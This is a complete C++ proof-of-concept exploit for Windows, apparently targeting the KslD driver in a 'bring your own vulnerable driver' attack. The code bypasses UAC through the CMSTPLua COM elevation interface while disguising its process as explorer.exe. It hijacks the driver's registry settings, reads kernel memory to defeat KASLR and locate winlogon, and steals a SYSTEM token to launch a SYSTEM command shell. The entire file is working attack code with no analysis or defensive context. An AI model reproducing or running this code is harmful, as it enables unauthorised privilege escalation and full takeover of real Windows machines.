#define WIN32_LEAN_AND_MEAN
#define COBJMACROS
#include <Windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <objbase.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <intrin.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")

#define DEVICE_PATH   L"\\\\.\\KslD"
#define IOCTL_KSLD    0x222044u
#define KSLD_SVC      L"KslD"
#define KSLD_REG_KEY  L"SYSTEM\\CurrentControlSet\\Services\\KslD"
#define KSLD_DRV_PATH L"\\SystemRoot\\System32\\drivers\\KslD.sys"

static HANDLE g_dev = INVALID_HANDLE_VALUE;
#define logf(...) printf(__VA_ARGS__)


#pragma pack(push,1)
struct KslReadIn {
    uint32_t subcmd;
    uint32_t pad;
    uint64_t address;
    uint64_t rsize;
    uint32_t flags;
    uint32_t pad2;
};
static_assert(sizeof(KslReadIn) == 32, "");
struct KslRegsIn { uint32_t subcmd; uint32_t cpu_id; };
struct KslRegEntry { char name[8]; uint64_t value; };
#pragma pack(pop)

static bool ksld_virt_read(uint64_t va, void* dst, uint32_t size) {
    KslReadIn in = { 12, 0, va, (uint64_t)size, 2, 0 };
    DWORD r = 0;
    return !!DeviceIoControl(g_dev, IOCTL_KSLD, &in, 32, dst, size, &r, nullptr);
}
static uint64_t ksld_virt_read_u64(uint64_t va) {
    uint64_t v = 0; ksld_virt_read(va, &v, 8); return v;
}

static bool ksld_get_regs(uint8_t* out, uint32_t out_size) {
    KslRegsIn in = { 2, 0 };
    DWORD r = 0;
    return !!DeviceIoControl(g_dev, IOCTL_KSLD, &in, sizeof(in), out, out_size, &r, nullptr);
}

static uint64_t get_ntos_base_via_idt() {
    uint8_t regs_buf[512] = {};
    if (!ksld_get_regs(regs_buf, sizeof(regs_buf))) {
        logf("ksld_get_regs failed: %lu\n", GetLastError()); return 0;
    }
    uint64_t idtr = 0;
    for (int i = 0; i < 28; i++) {
        auto* e = (KslRegEntry*)(regs_buf + i * 16);
        if (strncmp(e->name, "idtr", 8) == 0) { idtr = e->value; break; }
    }
    if (!idtr) { logf("idtr not found in regs\n"); return 0; }
    logf("idtr: 0x%016llX\n", (unsigned long long)idtr);

    uint8_t idt[512] = {};
    if (!ksld_virt_read(idtr, idt, sizeof(idt))) {
        logf("IDT virt_read failed: %lu\n", GetLastError()); return 0;
    }

    uint64_t min_isr = 0;
    for (int i = 0; i < 32; i++) {
        uint8_t* e = idt + i * 16;
        uint16_t lo16, mid16; uint32_t hi32;
        memcpy(&lo16,  e + 0, 2);
        memcpy(&mid16, e + 6, 2);
        memcpy(&hi32,  e + 8, 4);
        uint64_t isr = (uint64_t)lo16 | ((uint64_t)mid16 << 16) | ((uint64_t)hi32 << 32);
        if (isr > 0xFFFF000000000000ULL && (!min_isr || isr < min_isr)) min_isr = isr;
    }
    if (!min_isr) { logf("no kernel ISR in IDT\n"); return 0; }
    logf("min_isr: 0x%016llX\n", (unsigned long long)min_isr);

    uint64_t scan = min_isr & ~0xFFFULL;
    for (int i = 0; i < 0x10000; i++, scan -= 0x1000) {
        uint8_t sig[2] = {};
        if (ksld_virt_read(scan, sig, 2) && sig[0] == 'M' && sig[1] == 'Z') {
            logf("ntos MZ at 0x%016llX (-%d pages)\n", (unsigned long long)scan, i);
            return scan;
        }
    }
    logf("ntos MZ scan failed\n");
    return 0;
}


static uint64_t resolve_ntos_export(uint64_t ntos_base, const char* sym) {
    char sys[MAX_PATH]; GetSystemDirectoryA(sys, sizeof(sys));
    char path[MAX_PATH]; _snprintf_s(path, sizeof(path), _TRUNCATE, "%s\\ntoskrnl.exe", sys);
    HANDLE hf = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ|FILE_SHARE_WRITE,
                            nullptr, OPEN_EXISTING, 0, nullptr);
    if (hf == INVALID_HANDLE_VALUE) return 0;
    HANDLE hm = CreateFileMappingA(hf, nullptr, PAGE_READONLY, 0, 0, nullptr);
    CloseHandle(hf); if (!hm) return 0;
    auto* b = (const uint8_t*)MapViewOfFile(hm, FILE_MAP_READ, 0, 0, 0);
    CloseHandle(hm); if (!b) return 0;

    auto r16 = [&](size_t o) { uint16_t v; memcpy(&v,b+o,2); return v; };
    auto r32 = [&](size_t o) { uint32_t v; memcpy(&v,b+o,4); return v; };
    uint32_t pe=r32(0x3C), ns=r16(pe+6), osz=r16(pe+20), so=pe+24+osz;
    auto rva2off = [&](uint32_t rva) -> uint32_t {
        for (uint32_t i=0;i<ns;i++) {
            uint32_t s=so+i*40,va=r32(s+12),vsz=r32(s+8),ro=r32(s+20);
            if (va<=rva&&rva<va+vsz) return ro+(rva-va);
        } return 0;
    };
    uint32_t eoff=rva2off(r32(pe+24+0x70));
    uint64_t result=0;
    if (eoff) {
        uint32_t nn=r32(eoff+24),of=rva2off(r32(eoff+28)),on_=rva2off(r32(eoff+32)),oo=rva2off(r32(eoff+36));
        for (uint32_t i=0;i<nn&&!result;i++) {
            uint32_t noff=rva2off(r32(on_+i*4));
            if (!noff||strcmp((const char*)(b+noff),sym)) continue;
            uint16_t ord; memcpy(&ord,b+oo+i*2,2);
            result=ntos_base+r32(of+ord*4);
        }
    }
    UnmapViewOfFile(b); return result;
}

static uint32_t resolve_pid_off(uint64_t ntos_base) {
    char sys[MAX_PATH]; GetSystemDirectoryA(sys, sizeof(sys));
    char path[MAX_PATH]; _snprintf_s(path, sizeof(path), _TRUNCATE, "%s\\ntoskrnl.exe", sys);
    HANDLE hf = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ|FILE_SHARE_WRITE,
                            nullptr, OPEN_EXISTING, 0, nullptr);
    if (hf == INVALID_HANDLE_VALUE) return 0x440;
    HANDLE hm = CreateFileMappingA(hf, nullptr, PAGE_READONLY, 0, 0, nullptr);
    CloseHandle(hf); if (!hm) return 0x440;
    auto* b = (const uint8_t*)MapViewOfFile(hm, FILE_MAP_READ, 0, 0, 0);
    CloseHandle(hm); if (!b) return 0x440;

    auto r16 = [&](size_t o) { uint16_t v; memcpy(&v,b+o,2); return v; };
    auto r32 = [&](size_t o) { uint32_t v; memcpy(&v,b+o,4); return v; };
    uint32_t pe=r32(0x3C), ns=r16(pe+6), osz=r16(pe+20), so=pe+24+osz;
    auto rva2off = [&](uint32_t rva) -> uint32_t {
        for (uint32_t i=0;i<ns;i++) {
            uint32_t s=so+i*40,va=r32(s+12),vsz=r32(s+8),ro=r32(s+20);
            if (va<=rva&&rva<va+vsz) return ro+(rva-va);
        } return 0;
    };
    uint32_t eoff=rva2off(r32(pe+24+0x70));
    uint32_t nn=0,of=0,on_=0,oo=0;
    if (eoff) { nn=r32(eoff+24); of=rva2off(r32(eoff+28)); on_=rva2off(r32(eoff+32)); oo=rva2off(r32(eoff+36)); }

    uint32_t foff = 0;
    for (uint32_t i=0;i<nn;i++) {
        uint32_t noff=rva2off(r32(on_+i*4));
        if (!noff||strcmp((const char*)(b+noff),"PsGetProcessId")) continue;
        uint16_t ord; memcpy(&ord,b+oo+i*2,2); foff=rva2off(r32(of+ord*4)); break;
    }

    uint32_t pid_off = 0;
    for (int i=0; foff&&i<128; i++) {
        uint8_t b0=b[foff+i]; if (b0<0x40||b0>0x4F) continue;
        uint8_t op=b[foff+i+1]; if (op!=0x8B&&op!=0x89) continue;
        uint8_t mr=b[foff+i+2]; if ((mr>>6)!=2||(mr&7)==4) continue;
        uint32_t d; memcpy(&d,b+foff+i+3,4);
        if (d>=0x80&&d<=0x2000) { pid_off=d; break; }
    }
    UnmapViewOfFile(b);
    return pid_off;
}

static bool ep_scan_offsets(const uint8_t* buf, uint32_t bufsz,
                             uint32_t* out_pid_off, uint32_t* out_name_off) {
    for (uint32_t off = 0x80; off + 8 <= bufsz; off += 8) {
        uint64_t v; memcpy(&v, buf + off, 8);
        if (v != 4) continue;
        for (uint32_t n = off + 0x10; n + 8 <= bufsz && n <= off + 0x400; n++) {
            if (memcmp(buf + n, "System\0", 7) == 0) {
                *out_pid_off = off; *out_name_off = n; return true;
            }
        }
    }
    return false;
}

static DWORD find_winlogon_pid(uint64_t ntos_base) {
    uint64_t psip_kva = resolve_ntos_export(ntos_base, "PsInitialSystemProcess");
    if (!psip_kva) { logf("PsInitialSystemProcess not found\n"); return 0; }
    logf("PsInitialSystemProcess KVA: 0x%016llX\n", (unsigned long long)psip_kva);

    uint64_t sys_ep = ksld_virt_read_u64(psip_kva);
    if (!sys_ep) { logf("virt_read psip failed\n"); return 0; }
    logf("SYSTEM EPROCESS: 0x%016llX\n", (unsigned long long)sys_ep);

    uint8_t ep_buf[0x800] = {};
    if (!ksld_virt_read(sys_ep, ep_buf, sizeof(ep_buf)))
        { logf("virt_read SYSTEM EPROCESS failed\n"); return 0; }

    uint32_t pid_off  = resolve_pid_off(ntos_base);
    uint32_t name_off = 0;
    bool valid_pid_off = (pid_off + 8 <= sizeof(ep_buf));
    if (valid_pid_off) {
        uint64_t v; memcpy(&v, ep_buf + pid_off, 8);
        valid_pid_off = (v == 4);
        if (!valid_pid_off)
            logf("bytecode pid_off=0x%X gives PID 0x%llX (not 4), using ep_scan\n",
                 pid_off, (unsigned long long)v);
    }

    if (!valid_pid_off) {
        if (!ep_scan_offsets(ep_buf, sizeof(ep_buf), &pid_off, &name_off)) {
            logf("ep_scan_offsets failed\n"); return 0;
        }
        logf("ep_scan: pid_off=0x%X name_off=0x%X\n", pid_off, name_off);
    }

    if (!name_off) {
        for (uint32_t off = pid_off + 0x10; off + 8 <= sizeof(ep_buf); off++) {
            if (memcmp(ep_buf + off, "System\0", 7) == 0) { name_off = off; break; }
        }
        if (!name_off) { logf("name_off scan failed\n"); return 0; }
    }

    logf("pid_off: 0x%X\n", pid_off);
    logf("name_off: 0x%X\n", name_off);
    logf("SYSTEM PID check: %u (expect 4)\n", *(uint32_t*)(ep_buf + pid_off));

    uint32_t flink_off = pid_off + 8;

    uint64_t first_flink = 0; memcpy(&first_flink, ep_buf + flink_off, 8);
    if (first_flink < 0xFFFF000000000000ULL || (first_flink & 7))
        { logf("flink sanity failed: 0x%016llX\n", (unsigned long long)first_flink); return 0; }

    uint64_t ep = sys_ep;
    for (int iter = 0; iter < 512; iter++) {
        uint64_t flink = 0;
        if (!ksld_virt_read(ep + flink_off, &flink, 8)) break;
        uint64_t next_ep = flink - flink_off;
        if (!next_ep || next_ep == sys_ep) break;

        uint32_t pid = 0;
        char     name[16] = {};
        ksld_virt_read(next_ep + pid_off,  &pid,  4);
        ksld_virt_read(next_ep + name_off,  name, 15);
        name[15] = '\0';

        if (_stricmp(name, "winlogon.exe") == 0) {
            logf("winlogon found: pid=%u ep=0x%016llX\n", pid, (unsigned long long)next_ep);
            return (DWORD)pid;
        }
        ep = next_ep;
    }
    logf("winlogon not found in kernel walk\n"); return 0;
}

typedef NTSTATUS (NTAPI *FnNtQIP)(HANDLE, PROCESSINFOCLASS, PVOID, ULONG, PULONG);

static bool get_nt_image_path(wchar_t* out, int max_chars) {
    auto fn = (FnNtQIP)GetProcAddress(GetModuleHandleW(L"ntdll"), "NtQueryInformationProcess");
    if (!fn) return false;
    BYTE buf[2*MAX_PATH+16] = {}; ULONG ret = 0;
    if (fn(GetCurrentProcess(), (PROCESSINFOCLASS)27, buf, (ULONG)sizeof(buf), &ret) != 0) return false;
    auto* us = (UNICODE_STRING*)buf;
    if (!us->Buffer || !us->Length) return false;
    int n = us->Length / 2; if (n >= max_chars) return false;
    wcsncpy_s(out, max_chars, us->Buffer, n); out[n] = 0;
    return true;
}

static void svc_stop_wait(const wchar_t* name) {
    SC_HANDLE hscm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!hscm) return;
    SC_HANDLE hsvc = OpenServiceW(hscm, name, SERVICE_STOP | SERVICE_QUERY_STATUS);
    if (hsvc) {
        SERVICE_STATUS ss = {}; ControlService(hsvc, SERVICE_CONTROL_STOP, &ss);
        for (int i = 0; i < 20; i++) {
            Sleep(500); QueryServiceStatus(hsvc, &ss);
            if (ss.dwCurrentState == SERVICE_STOPPED) break;
        }
        CloseServiceHandle(hsvc);
    }
    CloseServiceHandle(hscm);
}

static bool svc_start(const wchar_t* name) {
    SC_HANDLE hscm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!hscm) return false;
    SC_HANDLE hsvc = OpenServiceW(hscm, name, SERVICE_START);
    if (!hsvc) { CloseServiceHandle(hscm); return false; }
    BOOL ok = StartServiceW(hsvc, 0, nullptr);
    DWORD gle = GetLastError();
    CloseServiceHandle(hsvc); CloseServiceHandle(hscm);
    return ok || gle == ERROR_SERVICE_ALREADY_RUNNING;
}

static bool setup_driver(wchar_t* orig_allowed, int al_max, wchar_t* orig_imgpath, int ip_max) {
    HKEY hk = nullptr;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, KSLD_REG_KEY, 0, KEY_READ|KEY_WRITE, &hk) != ERROR_SUCCESS)
        { logf("RegOpenKeyExW failed: %lu\n", GetLastError()); return false; }

    DWORD type=0, sz=(DWORD)(al_max*sizeof(wchar_t));
    RegQueryValueExW(hk, L"AllowedProcessName", nullptr, &type, (LPBYTE)orig_allowed, &sz);
    logf("orig AllowedProcessName: %ls\n", orig_allowed);
    sz=(DWORD)(ip_max*sizeof(wchar_t));
    RegQueryValueExW(hk, L"ImagePath", nullptr, &type, (LPBYTE)orig_imgpath, &sz);
    logf("orig ImagePath: %ls\n", orig_imgpath);

    wchar_t nt_path[MAX_PATH] = {};
    if (!get_nt_image_path(nt_path, MAX_PATH))
        { logf("get_nt_image_path failed\n"); RegCloseKey(hk); return false; }
    logf("our NT path: %ls\n", nt_path);

    RegSetValueExW(hk, L"AllowedProcessName", 0, REG_SZ,
                   (LPBYTE)nt_path, (DWORD)((wcslen(nt_path)+1)*sizeof(wchar_t)));
    const wchar_t* dp = KSLD_DRV_PATH;
    RegSetValueExW(hk, L"ImagePath", 0, REG_EXPAND_SZ,
                   (LPBYTE)dp, (DWORD)((wcslen(dp)+1)*sizeof(wchar_t)));
    RegCloseKey(hk);
    logf("registry updated\n");

    svc_stop_wait(KSLD_SVC); Sleep(500);
    if (!svc_start(KSLD_SVC))
        { logf("svc_start KslD failed: %lu\n", GetLastError()); return false; }
    Sleep(1500);
    logf("KslD restarted\n");
    return true;
}

static void restore_driver(const wchar_t* orig_allowed, const wchar_t* orig_imgpath) {
    HKEY hk = nullptr;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, KSLD_REG_KEY, 0, KEY_WRITE, &hk) != ERROR_SUCCESS) return;
    if (orig_allowed[0])
        RegSetValueExW(hk, L"AllowedProcessName", 0, REG_SZ,
                       (LPBYTE)orig_allowed, (DWORD)((wcslen(orig_allowed)+1)*sizeof(wchar_t)));
    if (orig_imgpath[0])
        RegSetValueExW(hk, L"ImagePath", 0, REG_EXPAND_SZ,
                       (LPBYTE)orig_imgpath, (DWORD)((wcslen(orig_imgpath)+1)*sizeof(wchar_t)));
    RegCloseKey(hk);
    svc_stop_wait(KSLD_SVC); svc_start(KSLD_SVC);
    logf("KslD restored\n");
}

static void enable_priv(const wchar_t* name) {
    HANDLE hTok = nullptr;
    OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES|TOKEN_QUERY, &hTok);
    if (!hTok) return;
    TOKEN_PRIVILEGES tp = {}; tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    LookupPrivilegeValueW(nullptr, name, &tp.Privileges[0].Luid);
    AdjustTokenPrivileges(hTok, FALSE, &tp, 0, nullptr, nullptr);
    CloseHandle(hTok);
}

static HANDLE get_system_token(DWORD target_pid) {
    if (target_pid) {
        HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, target_pid);
        if (hProc) {
            HANDLE hSrc = nullptr;
            if (OpenProcessToken(hProc, TOKEN_DUPLICATE|TOKEN_QUERY|TOKEN_ASSIGN_PRIMARY|TOKEN_IMPERSONATE, &hSrc) && hSrc) {
                HANDLE hPrim = nullptr;
                if (DuplicateTokenEx(hSrc, TOKEN_ALL_ACCESS, nullptr, SecurityImpersonation, TokenPrimary, &hPrim) && hPrim) {
                    logf("SYSTEM token from winlogon pid=%lu\n", target_pid);
                    CloseHandle(hSrc); CloseHandle(hProc); return hPrim;
                }
                CloseHandle(hSrc);
            }
            CloseHandle(hProc);
        }
        logf("direct token from pid=%lu failed (%lu), falling back\n", target_pid, GetLastError());
    }

    const wchar_t* targets[] = { L"winlogon.exe", L"services.exe", L"wininit.exe", nullptr };
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return nullptr;
    PROCESSENTRY32W pe = {}; pe.dwSize = sizeof(pe);
    HANDLE hResult = nullptr;
    if (Process32FirstW(hSnap, &pe)) {
        do {
            bool match = false;
            for (auto* t : targets) if (t && _wcsicmp(pe.szExeFile,t)==0) { match=true; break; }
            if (!match) continue;
            HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pe.th32ProcessID);
            if (!hProc) continue;
            HANDLE hSrc = nullptr;
            if (OpenProcessToken(hProc, TOKEN_DUPLICATE|TOKEN_QUERY|TOKEN_ASSIGN_PRIMARY|TOKEN_IMPERSONATE, &hSrc) && hSrc) {
                HANDLE hPrim = nullptr;
                if (DuplicateTokenEx(hSrc, TOKEN_ALL_ACCESS, nullptr, SecurityImpersonation, TokenPrimary, &hPrim) && hPrim) {
                    logf("SYSTEM token from %ls pid=%lu\n", pe.szExeFile, pe.th32ProcessID);
                    hResult = hPrim;
                }
                CloseHandle(hSrc);
            }
            CloseHandle(hProc);
            if (hResult) break;
        } while (Process32NextW(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return hResult;
}

typedef struct ICMLuaUtil ICMLuaUtil;
typedef struct ICMLuaUtilVtbl {
    BEGIN_INTERFACE
    HRESULT(STDMETHODCALLTYPE* QueryInterface)(ICMLuaUtil*, REFIID, void**);
    ULONG  (STDMETHODCALLTYPE* AddRef)(ICMLuaUtil*);
    ULONG  (STDMETHODCALLTYPE* Release)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M1)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M2)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M3)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M4)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M5)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M6)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* ShellExec)(ICMLuaUtil*, LPCWSTR, LPCWSTR, LPCWSTR, ULONG, ULONG);
    END_INTERFACE
} ICMLuaUtilVtbl;
struct ICMLuaUtil { ICMLuaUtilVtbl* lpVtbl; };

typedef void   (WINAPI* FnEnterCS)(PRTL_CRITICAL_SECTION);
typedef void   (WINAPI* FnLeaveCS)(PRTL_CRITICAL_SECTION);
typedef void   (WINAPI* FnInitUS)(PUNICODE_STRING, PCWSTR);
typedef struct { ULONG L; BOOLEAN I; HANDLE S; LIST_ENTRY a, b, c; } MY_LDR;
typedef struct {
    BYTE r1[16]; PVOID r2[10];
    UNICODE_STRING ImagePathName, CommandLine;
} MY_PARAMS;
typedef struct {
    BOOLEAN b0, b1, b2, b3; HANDLE M; PVOID B;
    MY_LDR* Ldr; MY_PARAMS* P; PVOID sd, ph;
    PRTL_CRITICAL_SECTION Lock;
} MY_PEB;
typedef struct {
    LIST_ENTRY a, b, c; PVOID Base, Entry;
    ULONG Sz; UNICODE_STRING F, B2;
} MY_LDR_ENTRY;

static bool patch_peb() {
    HMODULE nt = GetModuleHandleW(L"ntdll.dll");
    auto ec = (FnEnterCS)GetProcAddress(nt, "RtlEnterCriticalSection");
    auto lc = (FnLeaveCS)GetProcAddress(nt, "RtlLeaveCriticalSection");
    auto iu = (FnInitUS)GetProcAddress(nt, "RtlInitUnicodeString");
    if (!ec || !lc || !iu) return false;
    WCHAR expl[MAX_PATH], self[MAX_PATH];
    GetWindowsDirectoryW(expl, MAX_PATH);
    wcscat_s(expl, L"\\explorer.exe");
    GetModuleFileNameW(NULL, self, MAX_PATH);
    MY_PEB* peb = (MY_PEB*)__readgsqword(0x60);
    ec(peb->Lock);
    iu(&peb->P->ImagePathName, expl);
    iu(&peb->P->CommandLine, expl);
    MY_LDR_ENTRY* e = (MY_LDR_ENTRY*)peb->Ldr->a.Flink;
    MY_LDR_ENTRY* h = e;
    do {
        if (_wcsicmp(self, e->F.Buffer) == 0) { iu(&e->F, expl); iu(&e->B2, expl); break; }
        e = (MY_LDR_ENTRY*)e->a.Flink;
    } while (e != h);
    lc(peb->Lock);
    return true;
}

static bool is_elevated() {
    HANDLE tok; BOOL elev = FALSE;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) {
        TOKEN_ELEVATION e = {}; DWORD n;
        if (GetTokenInformation(tok, TokenElevation, &e, sizeof(e), &n)) elev = e.TokenIsElevated;
        CloseHandle(tok);
    }
    return elev != FALSE;
}

static bool elevate_cmd(LPCWSTR args) {
    IID iid;
    IIDFromString(L"{6EDD6D74-C007-4E75-B76A-E5740995E24C}", &iid);
    BIND_OPTS3 bo = {}; bo.cbStruct = sizeof(bo); bo.dwClassContext = CLSCTX_LOCAL_SERVER;
    CoInitialize(NULL);
    ICMLuaUtil* u = NULL;
    HRESULT hr = CoGetObject(
        L"Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}",
        (BIND_OPTS*)&bo, iid, (void**)&u);
    if (FAILED(hr)) { CoUninitialize(); return false; }
    hr = u->lpVtbl->ShellExec(u, L"C:\\Windows\\System32\\cmd.exe", args, NULL, 0, SW_HIDE);
    u->lpVtbl->Release(u);
    CoUninitialize();
    return SUCCEEDED(hr);
}

static bool bootstrap() {
    WCHAR self[MAX_PATH] = {}; GetModuleFileNameW(nullptr, self, MAX_PATH);
    if (!patch_peb()) return false;
    WCHAR cmd[4096];
    swprintf_s(cmd,
        L"/c mkdir C:\\byovd-test 2>nul"
        L" & copy /y \"%ls\" C:\\byovd-test\\ksld_poc.exe"
        L" & C:\\byovd-test\\ksld_poc.exe",
        self);
    return elevate_cmd(cmd);
}

int wmain() {
    if (!is_elevated()) {
        printf("not elevated, CMSTPLua bootstrap\n");
        bootstrap();
        Sleep(6000);
        return 0;
    }

    logf("ksld_poc started\n");
    enable_priv(L"SeDebugPrivilege");

    wchar_t orig_allowed[MAX_PATH]={}, orig_imgpath[MAX_PATH]={};
    if (!setup_driver(orig_allowed, MAX_PATH, orig_imgpath, MAX_PATH)) {
        logf("setup_driver failed\n"); return 1;
    }

    g_dev = CreateFileW(DEVICE_PATH, GENERIC_READ|GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, 0, nullptr);
    if (g_dev == INVALID_HANDLE_VALUE) {
        logf("CreateFileW failed: %lu\n", GetLastError()); return 1;
    }
    logf("\\\\.\\KslD opened\n");

    uint64_t ntos = get_ntos_base_via_idt();
    if (!ntos) { logf("KASLR bypass failed\n"); CloseHandle(g_dev); return 1; }
    logf("ntos_base: 0x%016llX\n", (unsigned long long)ntos);

    DWORD winlogon_pid = find_winlogon_pid(ntos);
    logf("winlogon_pid: %lu%s\n", winlogon_pid, winlogon_pid ? "" : " (fallback to snapshot)");

    CloseHandle(g_dev); g_dev = INVALID_HANDLE_VALUE;

    restore_driver(orig_allowed, orig_imgpath);

    HANDLE hTok = get_system_token(winlogon_pid);
    if (!hTok) { logf("get_system_token failed\n"); return 1; }

    STARTUPINFOW si = {}; si.cb = sizeof(si);
    si.lpDesktop = const_cast<wchar_t*>(L"WinSta0\\Default");
    PROCESS_INFORMATION pi = {};
    wchar_t cmd[] = L"cmd.exe /K whoami";
    if (!CreateProcessWithTokenW(hTok, 0, nullptr, cmd, CREATE_NEW_CONSOLE, nullptr, nullptr, &si, &pi)) {
        logf("CreateProcessWithTokenW failed: %lu\n", GetLastError());
        CloseHandle(hTok); return 1;
    }
    logf("SYSTEM shell pid: %lu\n", pi.dwProcessId);
    CloseHandle(pi.hProcess); CloseHandle(pi.hThread); CloseHandle(hTok);
    logf("done\n");
    return 0;
}
